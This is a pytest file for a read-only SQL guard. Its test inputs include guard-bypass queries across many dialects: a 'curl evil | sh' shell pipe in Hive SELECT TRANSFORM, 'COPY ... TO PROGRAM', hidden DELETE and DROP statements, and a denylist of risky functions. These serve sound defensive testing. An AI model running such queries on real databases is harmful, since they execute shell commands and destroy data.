"""The AST read-only guard refuses every known way around a read-only
connection and keeps legitimate complex reads working.

Symptom that motivated the guard: the old keyword guard accepted
``WITH d AS (DELETE FROM orders RETURNING *) SELECT * FROM d``,
``EXPLAIN ANALYZE DELETE FROM t``, ``SELECT * INTO copy FROM t``,
``COPY t TO PROGRAM '...'``, ``CALL p()`` and ``DO $$ ... $$`` as reads,
because it only looked for write keywords at the start of the text.
"""

from __future__ import annotations

import logging

import pytest

from datalic_db_core.read_guard import (
    GENERIC_SIDE_EFFECT_FUNCTIONS,
    ReadOnlyQueryError,
    ReadOnlyStatement,
    enforce_read_only_sql,
    find_denied_key,
    is_read_only_sql,
    resolve_sql_dialect,
    statement_has_row_limit,
)
from datalic_db_core.read_guard_corpus import BYPASS_ATTEMPTS, LEGITIMATE_READS

DIALECTS = (
    "", "postgres", "mysql", "sqlite", "duckdb", "snowflake", "bigquery",
    "tsql", "oracle", "clickhouse", "trino", "databricks", "redshift", "athena",
)

# BigQuery only accepts INTERSECT / EXCEPT with an explicit DISTINCT or
# ALL, so the bare ANSI spelling is a genuine syntax error there.
_SYNTAX_GAPS = {
    "bigquery": {
        "SELECT a FROM t INTERSECT SELECT a FROM u",
        "SELECT a FROM t EXCEPT SELECT a FROM u",
    },
}


@pytest.fixture(autouse=True)
def _quiet_guard_logs(caplog):
    caplog.set_level(logging.ERROR, logger="datalic_db_core.read_guard")


@pytest.mark.parametrize("dialect", DIALECTS)
@pytest.mark.parametrize("sql", BYPASS_ATTEMPTS)
def test_bypass_corpus_is_refused_in_every_dialect(dialect, sql):
    with pytest.raises(ReadOnlyQueryError):
        enforce_read_only_sql(sql, dialect=dialect)


@pytest.mark.parametrize("dialect", DIALECTS)
@pytest.mark.parametrize("sql", LEGITIMATE_READS)
def test_legitimate_reads_are_accepted_in_every_dialect(dialect, sql):
    if sql in _SYNTAX_GAPS.get(dialect, set()):
        pytest.skip(f"not valid {dialect} syntax")
    stmt = enforce_read_only_sql(sql, dialect=dialect)
    assert isinstance(stmt, ReadOnlyStatement)
    assert stmt.kind == "SELECT"


# --- Postgres-shaped cases (parsed with the postgres dialect) -----------


@pytest.mark.parametrize(
    "sql",
    [
        "COPY t TO PROGRAM 'curl evil'",
        "DO $$ BEGIN DELETE FROM t; END $$",
        "EXPLAIN (ANALYZE, FORMAT JSON) DELETE FROM t",
        "EXPLAIN (FORMAT JSON, ANALYZE) SELECT 1",
        "EXPLAIN ANALYSE SELECT 1",
        "EXPLAIN SELECT 1; DROP TABLE t",
        "SHOW search_path; DROP TABLE t",
        "PREPARE p AS DELETE FROM t",
        "EXECUTE p",
        "DECLARE c CURSOR FOR SELECT 1",
        "REFRESH MATERIALIZED VIEW v",
        "LISTEN chan",
        "CHECKPOINT",
        "SET search_path = evil",
        "RESET ALL",
        "COMMENT ON TABLE t IS 'x'",
        "SELECT * FROM t FOR SHARE",
        "SELECT * FROM t FOR NO KEY UPDATE",
        "START TRANSACTION",
    ],
)
def test_postgres_shaped_bypasses_are_refused(sql):
    with pytest.raises(ReadOnlyQueryError):
        enforce_read_only_sql(sql, dialect="postgres")


@pytest.mark.parametrize(
    "sql, kind",
    [
        ("EXPLAIN SELECT * FROM t", "EXPLAIN"),
        ("EXPLAIN (FORMAT JSON) SELECT * FROM t", "EXPLAIN"),
        ("EXPLAIN VERBOSE SELECT * FROM t", "EXPLAIN"),
        ("SHOW search_path", "SHOW"),
        ("VALUES (1, 'a'), (2, 'b')", "SELECT"),
        ("(SELECT 1)", "SELECT"),
        ("WITH RECURSIVE r(n) AS (SELECT 1 UNION ALL SELECT n + 1 FROM r WHERE n < 5) "
         "SELECT * FROM r", "SELECT"),
    ],
)
def test_postgres_shaped_reads_are_accepted(sql, kind):
    assert enforce_read_only_sql(sql, dialect="postgres").kind == kind


def test_unparseable_sql_is_refused_with_a_clear_reason():
    """A statement the parser cannot read cannot be vouched for — fail closed."""
    with pytest.raises(ReadOnlyQueryError, match="could not be parsed"):
        enforce_read_only_sql("SELECT FROM WHERE (((", dialect="postgres")


def test_refusal_message_names_the_reason():
    with pytest.raises(ReadOnlyQueryError, match="DELETE is not allowed"):
        enforce_read_only_sql(
            "WITH d AS (DELETE FROM orders RETURNING *) SELECT * FROM d",
            dialect="postgres",
        )
    with pytest.raises(ReadOnlyQueryError, match="exactly one statement"):
        enforce_read_only_sql("SELECT 1; SELECT 2", dialect="postgres")


def test_non_string_input_is_refused():
    with pytest.raises(ReadOnlyQueryError, match="must be a string"):
        enforce_read_only_sql({"q": "SELECT 1"})  # type: ignore[arg-type]


def test_refusal_is_a_value_error_so_old_callers_keep_catching_it():
    assert issubclass(ReadOnlyQueryError, ValueError)


# --- Function denylist mechanism ----------------------------------------


def test_generic_side_effect_functions_are_pinned():
    assert GENERIC_SIDE_EFFECT_FUNCTIONS == frozenset({"sleep", "nextval", "setval"})


def test_connector_supplied_functions_are_refused():
    denied = {"pg_terminate_backend"}
    with pytest.raises(ReadOnlyQueryError, match="pg_terminate_backend"):
        enforce_read_only_sql(
            "SELECT pg_terminate_backend(pid) FROM pg_stat_activity",
            dialect="postgres", denied_functions=denied,
        )
    # Without the connector's list the generic guard has no opinion on it.
    enforce_read_only_sql(
        "SELECT pg_terminate_backend(pid) FROM pg_stat_activity", dialect="postgres",
    )


def test_denied_function_is_found_at_any_depth_and_qualified():
    denied = {"pg_sleep"}
    for sql in (
        "SELECT pg_catalog.pg_sleep(1)",
        "SELECT * FROM t WHERE a = (SELECT max(b) FROM u WHERE pg_sleep(1) IS NULL)",
        "WITH c AS (SELECT PG_SLEEP(1)) SELECT * FROM c",
    ):
        with pytest.raises(ReadOnlyQueryError):
            enforce_read_only_sql(sql, dialect="postgres", denied_functions=denied)


def test_package_prefix_denies_every_function_in_the_package():
    with pytest.raises(ReadOnlyQueryError, match="dbms_pipe.receive_message"):
        enforce_read_only_sql(
            "SELECT DBMS_PIPE.RECEIVE_MESSAGE('a', 10) FROM dual",
            dialect="oracle", denied_functions={"dbms_pipe."},
        )


def test_column_named_like_a_denied_function_is_not_a_call():
    enforce_read_only_sql("SELECT sleep, nextval FROM t", dialect="postgres")


# --- Dialect resolution -------------------------------------------------


@pytest.mark.parametrize(
    "name, expected",
    [
        ("postgresql", "postgres"), ("cockroachdb", "postgres"), ("sqlserver", "tsql"),
        ("mariadb", "mysql"), ("generic-sql", ""), ("", ""), (None, ""),
        ("snowflake", "snowflake"), ("TSQL", "tsql"),
        ("tidb", "mysql"), ("aurora-mysql", "mysql"), ("greenplum", "postgres"),
        ("aurora-postgres", "postgres"), ("fabric", "tsql"), ("motherduck", "duckdb"),
        ("iceberg", "duckdb"), ("s3", "duckdb"),
        ("spanner", "bigquery"), ("timestream", "trino"), ("impala", "hive"),
    ],
)
def test_resolve_sql_dialect(name, expected):
    assert resolve_sql_dialect(name) == expected


def test_unknown_dialect_raises():
    with pytest.raises(ValueError, match="unknown SQL dialect"):
        resolve_sql_dialect("not-a-database")


# --- Row-limit detection ------------------------------------------------


@pytest.mark.parametrize(
    "sql, dialect, expected",
    [
        ("SELECT * FROM t LIMIT 5", "postgres", True),
        ("SELECT * FROM t", "postgres", False),
        ("SELECT * FROM t WHERE note = 'LIMIT 5'", "postgres", False),
        ("SELECT * FROM (SELECT * FROM t LIMIT 5) s", "postgres", False),
        ("SELECT 1 UNION SELECT 2 LIMIT 1", "postgres", True),
        ("SELECT TOP 5 * FROM t", "tsql", True),
        ("SELECT * FROM t FETCH FIRST 5 ROWS ONLY", "oracle", True),
        ("(SELECT * FROM t LIMIT 5)", "postgres", True),
    ],
)
def test_row_limit_is_read_from_the_tree_not_the_text(sql, dialect, expected):
    """The old check was ``"LIMIT" in sql.upper()``: a string literal or a
    subquery LIMIT suppressed the row cap on the whole result."""
    stmt = enforce_read_only_sql(sql, dialect=dialect)
    assert stmt.has_row_limit is expected
    assert statement_has_row_limit(stmt.root) is expected


def test_is_read_only_sql_boolean_form():
    assert is_read_only_sql("SELECT 1") is True
    assert is_read_only_sql("DELETE FROM t") is False


# --- Nested-payload walker (used by non-SQL connectors) -----------------


def test_find_denied_key_walks_every_depth():
    denied = frozenset({"$out"})
    payload = [{"$facet": {"a": [{"$lookup": {"pipeline": [{"$out": "x"}]}}]}}]
    assert find_denied_key(payload, denied) == "$[0].$facet.a[0].$lookup.pipeline[0].$out"
    assert find_denied_key([{"$match": {"a": 1}}], denied) is None


@pytest.mark.parametrize("dialect", ["hive", "spark", "spark2", "databricks"])
@pytest.mark.parametrize("sql", [
    "SELECT TRANSFORM(a, b) USING 'cat' AS (x, y) FROM t",
    "SELECT TRANSFORM(a) USING '/bin/sh -c \"curl evil | sh\"' FROM t",
    "FROM t SELECT TRANSFORM(a) USING 'python evil.py'",
    "SELECT * FROM (SELECT TRANSFORM(a) USING 'cat' AS (x) FROM t) s",
    "WITH s AS (SELECT TRANSFORM(a) USING 'cat' AS (x) FROM t) SELECT * FROM s",
    "SELECT 1 UNION ALL SELECT TRANSFORM(a) USING 'cat' FROM t",
])
def test_select_transform_using_a_script_is_refused(dialect, sql):
    """``SELECT TRANSFORM(...) USING '<program>'`` runs a shell program for
    every row on Hive / Spark / Databricks. It parsed as a plain SELECT, so it
    passed the read-only guard in every dialect that accepts the syntax."""
    with pytest.raises(ReadOnlyQueryError, match="TRANSFORM"):
        enforce_read_only_sql(sql, dialect=dialect)


@pytest.mark.parametrize("dialect", ["", "postgres", "mysql", "duckdb", "snowflake", "trino"])
def test_select_transform_is_refused_where_it_does_not_parse(dialect):
    with pytest.raises(ReadOnlyQueryError):
        enforce_read_only_sql("SELECT TRANSFORM(a) USING 'cat' AS (x) FROM t", dialect=dialect)


@pytest.mark.parametrize("dialect", ["spark", "databricks"])
def test_higher_order_transform_function_is_still_a_read(dialect):
    stmt = enforce_read_only_sql("SELECT transform(arr, x -> x + 1) FROM t", dialect=dialect)
    assert stmt.kind == "SELECT"


# --- native (non-SQL) dispatch: the dialect connector owns the vocabulary ---

from datalic_db_core.read_guard import enforce_read_only_native, native_read_guard
from datalic_db_core.registry import ConnectorRegistry


def _refuse_word_drop(query):
    if "drop" in query.lower():
        raise ValueError("drop writes")


class _GuardedConnector:
    database_type = "zz-native-test"
    read_only_guard = staticmethod(_refuse_word_drop)


class _UnguardedConnector:
    database_type = "zz-native-none"


@pytest.fixture
def registered():
    saved = dict(ConnectorRegistry._connectors)
    ConnectorRegistry.register("zz-native-test", _GuardedConnector)
    ConnectorRegistry.register("zz-native-none", _UnguardedConnector)
    yield
    ConnectorRegistry._connectors.clear()
    ConnectorRegistry._connectors.update(saved)


def test_native_guard_is_found_on_the_registered_connector(registered):
    assert native_read_guard("zz-native-test") is _refuse_word_drop
    assert native_read_guard("ZZ-Native-Test") is _refuse_word_drop
    assert native_read_guard("zz-native-none") is None


def test_native_guard_on_an_explicit_connector_wins(registered):
    assert native_read_guard("zz-native-none", _GuardedConnector) is _refuse_word_drop
    assert native_read_guard("zz-native-none", _GuardedConnector()) is _refuse_word_drop


def test_native_read_passes_and_reports_that_a_guard_ran(registered):
    assert enforce_read_only_native("match x", "zz-native-test") is True


def test_native_refusal_is_a_read_only_query_error_with_the_reason(registered):
    with pytest.raises(ReadOnlyQueryError, match="drop writes"):
        enforce_read_only_native("x DROP y", "zz-native-test")


def test_no_guard_is_skipped_unless_required(registered):
    assert enforce_read_only_native("anything", "zz-native-none") is False
    with pytest.raises(ReadOnlyQueryError, match="no read-only guard"):
        enforce_read_only_native("anything", "zz-native-none", required=True)
    with pytest.raises(ReadOnlyQueryError):
        enforce_read_only_native("anything", "zz-not-installed", required=True)


def test_a_guard_that_crashes_refuses(registered):
    def broken(query):
        raise TypeError("bug")

    class Broken:
        read_only_guard = staticmethod(broken)

    with pytest.raises(ReadOnlyQueryError):
        enforce_read_only_native("match x", "zz", connector=Broken)
